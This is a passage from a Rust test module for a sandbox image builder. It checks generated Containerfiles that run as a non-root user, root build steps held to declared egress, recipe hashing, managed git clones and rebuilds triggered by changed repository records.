        *pulling.builder.fail.lock().unwrap() = false;
        let Ensured::Rebuilt(image) = ensure_base(&pulling, &cfg, &store, repo, true).await else {
            panic!("it builds");
        };
        assert_eq!(note(), None);
        *pulling.builder.down.lock().unwrap() = Some(refused.into());
        ensure_base(&pulling, &cfg, &store, repo, true).await;
        assert_eq!(note().unwrap().using, Some(image));
    }

    /// A sandbox is never root: the node's layer gives the base's user the
    /// workspace, the cache and its home, and ends as that user. Its keys are
    /// its own.
    #[tokio::test]
    async fn the_layer_runs_as_the_sandbox_user() {
        let source = "localhost/tracon-repo-app-src@sha256:abc";
        assert_eq!(
            normalised(source, &pod()),
            r#"FROM localhost/tracon-repo-app-src@sha256:abc
USER 0:0
RUN mkdir -p /work /cache /home/harness && chown 65532:65532 /work /cache && chown -R 65532:65532 /home/harness && if ! grep -q '^[^:]*:[^:]*:65532:' /etc/passwd 2>/dev/null; then echo 'harness:x:65532:65532::/home/harness:/bin/sh' >> /etc/passwd; fi && if ! grep -q '^[^:]*:[^:]*:65532:' /etc/group 2>/dev/null; then echo 'harness:x:65532:' >> /etc/group; fi && if [ -d /etc/profile.d ]; then printf 'export PATH="%s"\n' "$PATH" > /etc/profile.d/zz-tracon-path.sh; fi
ENV HOME=/home/harness
WORKDIR /work
USER 65532:65532
ENTRYPOINT []
"#
        );

        // The uid and the home are the profile's.
        let agent = RunAs {
            uid: 1000,
            home: "/home/agent".into(),
        };
        let other = normalised(source, &agent);
        assert!(other.contains("chown 1000:1000 /work /cache && chown -R 1000:1000 /home/agent"));
        assert!(other.contains("'harness:x:1000:1000::/home/agent:/bin/sh'"));
        assert!(other.contains("ENV HOME=/home/agent\n") && other.contains("USER 1000:1000\n"));

        let tmp = checkout();
        let repo = tmp.path();
        let sandbox = recipe(&Config::default(), repo, &entry(repo), &pod())
            .await
            .unwrap();
        let elsewhere = recipe(&Config::default(), repo, &entry(repo), &agent)
            .await
            .unwrap();
        assert_ne!(sandbox.hash, elsewhere.hash);
        assert_eq!(
            (sandbox.context_tree, sandbox.source_commit),
            (elsewhere.context_tree, elsewhere.source_commit)
        );
    }

    fn stepped(repo: &Path) -> Repo {
        Repo {
            path: repo.to_path_buf(),
            build: vec![
                "apt-get update".into(),
                "apt-get install -y --no-install-recommends jq".into(),
            ],
            egress: vec!["apt".into()],
            ..Default::default()
        }
    }

    #[test]
    fn build_steps_run_as_root_in_roots_home_one_each_and_end_as_the_bases_user() {
        let file = steps_containerfile(
            "ghcr.io/cosmicspork/tracon-sandbox-base@sha256:ab",
            &["apt-get update".into(), "echo \"a b\" \\\nexit 3".into()],
        );
        assert_eq!(
            file,
            r#"FROM ghcr.io/cosmicspork/tracon-sandbox-base@sha256:ab
USER 0:0
ENV HOME=/root
RUN ["/bin/sh","-ec","apt-get update"]
RUN ["/bin/sh","-ec","echo \"a b\" \\\nexit 3"]
USER 65532:65532
ENV HOME=/home/harness
WORKDIR /work
"#
        );
    }

    #[tokio::test]
    async fn a_steps_recipe_is_keyed_on_the_base_the_steps_and_their_egress_alone() {
        let dir = tempfile::tempdir().unwrap();
        let repo = dir.path();
        let base = "localhost/base@sha256:aa";
        let recipe = steps_recipe(repo, &stepped(repo), base).await.unwrap();
        assert_eq!(recipe.steps, stepped(repo).build);
        assert_eq!(recipe.steps_base, base);
        assert!(recipe.dockerfile.is_empty() && recipe.context.is_empty());
        assert!(
            recipe
                .steps_egress
                .iter()
                .any(|host| host == "snapshot.ubuntu.com"),
            "{:?}",
            recipe.steps_egress
        );
        assert!(recipe.source_commit.is_empty(), "no commit, still a recipe");

        // A commit is recorded with the build and is no part of its key.
        sh(
            repo,
            "git init -q -b main . && git config user.email t@e && git config user.name t \
             && git config commit.gpgsign false && git commit -q --allow-empty -m one",
        );
        let committed = steps_recipe(repo, &stepped(repo), base).await.unwrap();
        assert_eq!(committed.hash, recipe.hash);
        assert_eq!(committed.source_ref, "HEAD");
        assert!(!committed.source_commit.is_empty());

        let mut steps = stepped(repo);
        steps.build.push("true".into());
        let mut egress = stepped(repo);
        egress.egress.push("pypi".into());
        for (entry, base) in [
            (stepped(repo), "localhost/base@sha256:bb"),
            (steps, base),
            (egress, base),
        ] {
            let changed = steps_recipe(repo, &entry, base).await.unwrap();
            assert_ne!(changed.hash, recipe.hash, "{entry:?} on {base}");
        }
    }

    /// What the stock-base refusal turns away, build steps are the way
    /// round: an entry naming them passes it.
    #[tokio::test]
    async fn build_steps_are_what_the_stock_base_refusal_points_at() {
        let dir = tempfile::tempdir().unwrap();
        assert_eq!(refusal(dir.path(), &stepped(dir.path())).await, None);
        let image = Repo {
            image: Some("ghcr.io/astral-sh/uv@sha256:35b0".into()),
            build: Vec::new(),
            ..stepped(dir.path())
        };
        let refused = off_the_stock_base(&image, None).unwrap();
        assert!(refused.contains("root `build` steps"), "{refused}");
    }

    #[tokio::test]
    async fn build_steps_build_one_image_on_the_base_held_to_their_egress() {
        let dir = tempfile::tempdir().unwrap();
        let repo = dir.path().join("app");
        std::fs::create_dir_all(&repo).unwrap();
        let recipe = steps_recipe(&repo, &stepped(&repo), "localhost/base@sha256:aa")
            .await
            .unwrap();
        let builder = FakeBuilder::default();
        let id = uuid::Uuid::now_v7().to_string();
        let built = build_steps(&builder, &builder, &repo, &recipe, &id)
            .await
            .unwrap();
        assert!(built.source.is_empty(), "no source image to remove with it");
        let builds = builder.builds.lock().unwrap();
        assert_eq!(builds.len(), 1, "one image, nothing layered over it");
        let (tag, containerfile, context) = &builds[0];
        assert_eq!(*tag, build_tag(&image_name(&repo), &recipe.hash, &id));
        assert_eq!(
            *containerfile,
            steps_containerfile("localhost/base@sha256:aa", &recipe.steps)
        );
        assert!(context.is_empty(), "no build context: {context:?}");
        assert_eq!(
            *builder.egress.lock().unwrap(),
            std::slice::from_ref(&recipe.steps_egress)
        );
        assert!(built.image.image.starts_with(&image_name(&repo)));
    }

    fn sh_out(dir: &Path, script: &str) -> String {
        let out = std::process::Command::new("sh")
            .arg("-c")
            .arg(script)
            .current_dir(dir)
            .output()
            .unwrap();
        assert!(
            out.status.success(),
            "{script}: {}",
            String::from_utf8_lossy(&out.stderr)
        );
        String::from_utf8_lossy(&out.stdout).trim().to_string()
    }

    /// A bare repository standing in for the forge of `github.com/<owner>/proj`
    /// with one commit on `main`, and where its managed clone goes.
    fn forge_stand_in(tag: &str) -> (tempfile::TempDir, PathBuf, String) {
        let tmp = tempfile::tempdir().unwrap();
        let tip = sh_out(
            tmp.path(),
            "git init -q --bare -b main upstream.git && git clone -q upstream.git work 2>/dev/null \
             && cd work && echo one > Dockerfile && git add Dockerfile \
             && git -c user.name=t -c user.email=t@t commit -qm one && git push -q origin main \
             && git rev-parse HEAD",
        );
        let owner = format!("{tag}-{}", uuid::Uuid::now_v7().simple());
        let clone = crate::forge::managed_root(&Config::state_dir())
            .join("github.com")
            .join(&owner)
            .join("proj");
        crate::forge::test_forge::stand_in(
            &format!("github.com/{owner}/proj"),
            &tmp.path().join("upstream.git"),
        );
        (tmp, clone, tip)
    }

    /// A `[[repo]]` entry for a managed clone no session has made yet still
    /// gets its default branch read, for a snapshot or a build's recipe: the
    /// clone is made first, as `tracon repo build` makes it (#1191).
    #[tokio::test]
    async fn a_managed_clone_not_on_disk_is_made_before_its_default_branch_is_read() {
        let (_forge, clone, tip) = forge_stand_in("uncloned");
        assert!(!clone.exists());
        assert_eq!(
            managed_default_commit(&clone).await,
            Ok(("origin/main".to_string(), tip))
        );
        assert!(clone.join(".git").exists());
        let _ = std::fs::remove_dir_all(clone.parent().unwrap());
    }

    /// A clone that cannot be made is refused with why, and not asked of the
    /// forge again on the next read: a snapshot is looked for on every check.
    #[tokio::test]
    async fn a_managed_clone_that_cannot_be_made_is_not_tried_on_every_read() {
        let (forge, clone, _) = forge_stand_in("unreachable");
        let upstream = forge.path().join("upstream.git");
        let away = forge.path().join("away.git");
        std::fs::rename(&upstream, &away).unwrap();
        let refused = managed_default_commit(&clone).await.unwrap_err();
        assert!(refused.contains("could not be cloned"), "{refused}");
        assert!(refused.contains(&clone.display().to_string()), "{refused}");
        // The forge is back, but the next read does not ask it yet.
        std::fs::rename(&away, &upstream).unwrap();
        assert_eq!(managed_default_commit(&clone).await.unwrap_err(), refused);
        assert!(!clone.exists());
        unmade().lock().unwrap().remove(&clone);
        assert!(managed_default_commit(&clone).await.is_ok());
        let _ = std::fs::remove_dir_all(clone.parent().unwrap());
    }

    /// A managed clone's `origin/HEAD` that gives no commit is told apart:
    /// missing, dangling, or a plain ref, each with the clone's path and
    /// what Git said.
    #[tokio::test]
    async fn a_broken_origin_head_says_how_it_is_broken() {
        let (_forge, clone, _) = forge_stand_in("broken-head");
        managed_default_commit(&clone).await.unwrap();
        let at = clone.display().to_string();

        sh(&clone, "git symbolic-ref --delete refs/remotes/origin/HEAD");
        let missing = default_commit(&clone).await.unwrap_err();
        assert!(missing.contains("has no origin/HEAD"), "{missing}");
        assert!(missing.contains(&at), "{missing}");
        assert!(missing.contains("fatal"), "{missing}");

        sh(
            &clone,
            "git symbolic-ref refs/remotes/origin/HEAD refs/remotes/origin/gone",
        );
        let dangling = default_commit(&clone).await.unwrap_err();
        assert!(dangling.contains("refs/remotes/origin/gone"), "{dangling}");
        assert!(dangling.contains("dangling"), "{dangling}");
        assert!(dangling.contains(&at), "{dangling}");

        sh(
            &clone,
            "git symbolic-ref --delete refs/remotes/origin/HEAD \
             && git update-ref refs/remotes/origin/HEAD \
                $(git rev-parse origin/main^{tree})",
        );
        let plain = default_commit(&clone).await.unwrap_err();
        assert!(plain.contains("not a symbolic ref"), "{plain}");
        assert!(plain.contains(&at), "{plain}");
        let _ = std::fs::remove_dir_all(clone.parent().unwrap());
    }

    /// A changed record rebuilds the repository where this node built it,
    /// says so, and removes what the old record built; a repository this
    /// node never built, or already built for the current record, is left
    /// alone, and a rebuild that fails says at which step.
    #[tokio::test]
    async fn a_changed_record_rebuilds_where_it_was_built_and_removes_the_old() {
        use crate::repo_rebuild::reconcile;
        let root = tempfile::tempdir().unwrap();
        let repo = root.path().join("github.com/acme/orbit");
        std::fs::create_dir_all(&repo).unwrap();
        sh(
            &repo,
            "git init -q -b main . && git config user.email t@e && git config user.name t \
             && mkdir .devcontainer && printf 'FROM ${TRACON_SANDBOX_BASE}\\nCOPY tool.conf /etc/\\n' > .devcontainer/Dockerfile \
             && printf 'FROM ${TRACON_SANDBOX_BASE}\\nRUN true\\n' > .devcontainer/Other.Dockerfile \
             && echo a > .devcontainer/tool.conf \
             && git add -A && git commit -qm one \
             && git update-ref refs/remotes/origin/main HEAD \
             && git symbolic-ref refs/remotes/origin/HEAD refs/remotes/origin/main",
        );
        let cfg = Config::pod_hosted();
        let store = Store::open_in_memory().unwrap();
        let pulling = Pulling {
            builder: FakeBuilder::default(),
        };
        let identity = "github.com/acme/orbit";
        let record = |issued_ms: i64, dockerfile: &str| {
            let setup = crate::repo_records::setup_json(&Repo {
                path: identity.into(),
                dockerfile: Some(dockerfile.into()),
                ..Default::default()
            });
            let record = proto::repo_record::RepoRecord {
                channel: "personal".into(),
                repo: identity.into(),
                issued_ms,
                setup: Some(setup),
                sig_hex: "00".into(),
            };
            assert!(store.repo_record_put(&record, "op", issued_ms).unwrap());
            crate::repo_records::load(&cfg, &store);
        };
        let own = || store.repo_build_get(identity, "me").unwrap().unwrap().build;

        record(1, ".devcontainer/Dockerfile");
        assert_eq!(
            reconcile(&pulling, &cfg, &store, "me").await,
            0,
            "never built here"
        );

        let Ensured::Rebuilt(old) = ensure_base(&pulling, &cfg, &store, &repo, false).await else {
            panic!("it builds");
        };
        let built = pulling.builder.builds.lock().unwrap().len();
        // The first pass finds the current record built, and builds nothing.
        assert_eq!(reconcile(&pulling, &cfg, &store, "me").await, 1);
        assert_eq!((own().issued_ms, own().state.as_str()), (1, "built"));
        assert_eq!(pulling.builder.builds.lock().unwrap().len(), built);
        assert_eq!(reconcile(&pulling, &cfg, &store, "me").await, 0);

        // A changed record rebuilds, and the old image goes. The fake store
        // still answers for it, so it is kept to try again.
        record(2, ".devcontainer/Other.Dockerfile");
        assert_eq!(reconcile(&pulling, &cfg, &store, "me").await, 1);
        assert_eq!((own().issued_ms, own().state.as_str()), (2, "built"));
        assert!(pulling.builder.builds.lock().unwrap().len() > built);
        assert!(pulling.builder.removed.lock().unwrap().contains(&old));
        let retired = store.kv_get("repo_retired_images").unwrap().unwrap();
        assert!(retired.contains(&old), "{retired}");
        let current = store
            .ready_repo_image(&repo.to_string_lossy(), BASE)
            .unwrap()
            .unwrap();
        assert!(!pulling
            .builder
            .removed
            .lock()
            .unwrap()
            .contains(&current.image));

        // Gone on a later pass, it is no longer kept.
        *pulling.builder.pruned.lock().unwrap() = true;
        assert_eq!(reconcile(&pulling, &cfg, &store, "me").await, 0);
        assert_eq!(store.kv_get("repo_retired_images").unwrap(), None);
        *pulling.builder.pruned.lock().unwrap() = false;

        // A rebuild that fails says where, and is not retried on its own.
        *pulling.builder.fail.lock().unwrap() = true;
        record(3, ".devcontainer/Dockerfile");
        assert_eq!(reconcile(&pulling, &cfg, &store, "me").await, 1);
        let failed = own();
        assert_eq!(
            (
                failed.issued_ms,
                failed.state.as_str(),
                failed.step.as_deref()
            ),
            (3, "failed", Some("image"))
        );
        assert!(failed.error.is_some());
        assert_eq!(reconcile(&pulling, &cfg, &store, "me").await, 0);
    }

    /// A node whose runtime lost its builder does not rebuild a changed
    /// record of a repository it built before: it says once that it does
    /// not build there, and nothing fails (#1385).
    #[tokio::test]
    async fn a_node_with_no_builder_says_so_instead_of_failing_a_rebuild() {
        use crate::repo_rebuild::reconcile;
        let root = tempfile::tempdir().unwrap();
        let repo = root.path().join("github.com/acme/orbit");
        std::fs::create_dir_all(&repo).unwrap();
        sh(
            &repo,
            "git init -q -b main . && git config user.email t@e && git config user.name t \
             && mkdir .devcontainer && printf 'FROM ${TRACON_SANDBOX_BASE}\\nRUN true\\n' > .devcontainer/Dockerfile \
             && git add -A && git commit -qm one \
             && git update-ref refs/remotes/origin/main HEAD \
             && git symbolic-ref refs/remotes/origin/HEAD refs/remotes/origin/main",
        );
        let cfg = Config::pod_hosted();
        let store = Store::open_in_memory().unwrap();
        let pulling = Pulling {
            builder: FakeBuilder::default(),
        };
        let identity = "github.com/acme/orbit";
        let record = |issued_ms: i64| {
            let setup = crate::repo_records::setup_json(&Repo {
                path: identity.into(),
                dockerfile: Some(".devcontainer/Dockerfile".into()),
                ..Default::default()
            });
            let record = proto::repo_record::RepoRecord {
                channel: "personal".into(),
                repo: identity.into(),
                issued_ms,
                setup: Some(setup),
                sig_hex: "00".into(),
            };
            assert!(store.repo_record_put(&record, "op", issued_ms).unwrap());
            crate::repo_records::load(&cfg, &store);
        };
        record(1);
        let Ensured::Rebuilt(_) = ensure_base(&pulling, &cfg, &store, &repo, false).await else {
            panic!("it builds while it has a builder");
        };
        // The builder goes, then the record changes.
        *pulling.builder.absent.lock().unwrap() = true;
        let built = pulling.builder.builds.lock().unwrap().len();
        record(2);
        assert_eq!(reconcile(&pulling, &cfg, &store, "me").await, 0);
        let own = store.repo_build_get(identity, "me").unwrap().unwrap().build;
        assert_eq!((own.issued_ms, own.state.as_str()), (2, "no_builder"));
        assert_eq!((own.step, own.error), (None, None));
        assert_eq!(pulling.builder.builds.lock().unwrap().len(), built);
        // Said once: a later pass leaves it be.
        let at = own.at_ms;
        assert_eq!(reconcile(&pulling, &cfg, &store, "me").await, 0);
        assert_eq!(
            store
                .repo_build_get(identity, "me")
                .unwrap()
                .unwrap()
                .build
                .at_ms,
            at
        );
    }

    /// A record of a repository built from steps that changes before the
    /// boundary pins the stock base is held back, not failed, and built by
    /// the first pass after the pin (#1384).
    #[tokio::test]
    async fn a_steps_rebuild_waits_for_the_pinned_base() {
        use crate::repo_rebuild::reconcile;
        let root = tempfile::tempdir().unwrap();
        let repo = root.path().join("github.com/acme/steps");
        std::fs::create_dir_all(&repo).unwrap();
        sh(
            &repo,
            "git init -q -b main . && git config user.email t@e && git config user.name t \
             && git commit -q --allow-empty -m one \
             && git update-ref refs/remotes/origin/main HEAD \
             && git symbolic-ref refs/remotes/origin/HEAD refs/remotes/origin/main",
        );
        let cfg = Config::pod_hosted();
        let store = Store::open_in_memory().unwrap();
        let pulling = Pulling {
            builder: FakeBuilder::default(),
        };
        let identity = "github.com/acme/steps";
        let record = |issued_ms: i64, step: &str| {
            let setup = crate::repo_records::setup_json(&Repo {
                path: identity.into(),
                build: vec![step.into()],
                ..Default::default()
            });
            let record = proto::repo_record::RepoRecord {
                channel: "personal".into(),
                repo: identity.into(),
                issued_ms,
                setup: Some(setup),
                sig_hex: "00".into(),
            };
            assert!(store.repo_record_put(&record, "op", issued_ms).unwrap());
            crate::repo_records::load(&cfg, &store);
        };
        let own = || {
            store
                .repo_build_get(identity, "me")
                .unwrap()
                .map(|row| row.build)
        };

        crate::sandbox_images::pin("base", "localhost/base@sha256:aa");
        record(1, "true");
        let Ensured::Rebuilt(_) = ensure_base(&pulling, &cfg, &store, &repo, false).await else {
            panic!("it builds");
        };
        assert_eq!(reconcile(&pulling, &cfg, &store, "me").await, 1);
        assert_eq!(own().unwrap().issued_ms, 1);

        // A restart: the record changes before the boundary has converged.
        crate::sandbox_images::unpin_for_test();
        record(2, "echo two");
        assert_eq!(reconcile(&pulling, &cfg, &store, "me").await, 0);
        let held = own().unwrap();
        assert_eq!((held.issued_ms, held.state.as_str()), (1, "built"));

        // The pin comes; the next pass builds the current record.
        crate::sandbox_images::pin("base", "localhost/base@sha256:aa");
        assert_eq!(reconcile(&pulling, &cfg, &store, "me").await, 1);
        let built = own().unwrap();
        assert_eq!((built.issued_ms, built.state.as_str()), (2, "built"));
    }
}
